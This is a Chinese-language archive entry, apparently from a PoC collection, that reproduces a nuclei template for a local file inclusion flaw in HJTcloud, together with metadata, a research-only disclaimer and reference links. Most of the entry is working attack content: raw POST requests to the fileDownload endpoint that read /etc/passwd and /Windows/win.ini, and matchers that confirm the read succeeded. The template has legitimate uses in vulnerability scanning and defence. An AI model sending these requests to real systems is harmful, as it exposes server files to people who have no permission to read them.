---
title: 'hjtcloud-arbitrary-file-read: HJTcloud - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: hjtcloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hjtcloud-arbitrary-file-read.yaml
biupoc_url: https://poc.biu.life/ti/GbAJZZCG7K8YhLKY4oGa99eAxsxot98Qm1Et8SnTt6sEr8F022AIiW5ND-XCzxq4xHhpxRHeznZmaQX9YYLPjuvBbHyX8_uK6mdhZQhNa3k
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hjtcloud-arbitrary-file-read.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.2
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/bugs.txt
- https://www.scribd.com/document/750003702/nykaa
- https://www.ddosi.org/one-fox-v5/
---

# hjtcloud-arbitrary-file-read: HJTcloud - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GbAJZZCG7K8YhLKY4oGa99eAxsxot98Qm1Et8SnTt6sEr8F022AIiW5ND-XCzxq4xHhpxRHeznZmaQX9YYLPjuvBbHyX8_uK6mdhZQhNa3k) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hjtcloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HJTcloud is vulnerable to local file inclusion.

## PoC

```yaml
id: hjtcloud-arbitrary-file-read

info:
  name: HJTcloud - Local File Inclusion
  author: pikpikcu
  severity: high
  description: HJTcloud is vulnerable to local file inclusion.
  reference:
    - https://mp.weixin.qq.com/s/w2pkj5ADN7b5uxe-wmfGbw
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 2
  tags: hjtcloud,lfi,vuln

http:
  - raw:
      - |
        POST /fileDownload?action=downloadBackupFile HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/plain, */*
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        fullPath=/etc/passwd
      - |
        POST /fileDownload?action=downloadBackupFile HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json, text/plain, */*
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        fullPath=/Windows/win.ini

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
          - "bit app support"
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100a30be9d30294d90f9a9c0a6f87bc24bb1bdd60cc8e1ad8cd016e7ad529fff4620220733eb5c682c16f688c2e3e5ea6b543a6bd5651e8ab41d321b5c5de968759c19d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hjtcloud-arbitrary-file-read-hjtcloud-local-file-inclusion.yaml`](../../pocs/2025/2025_hjtcloud-arbitrary-file-read-hjtcloud-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hjtcloud-arbitrary-file-read.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.2
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/bugs.txt
- https://www.scribd.com/document/750003702/nykaa
- https://www.ddosi.org/one-fox-v5/
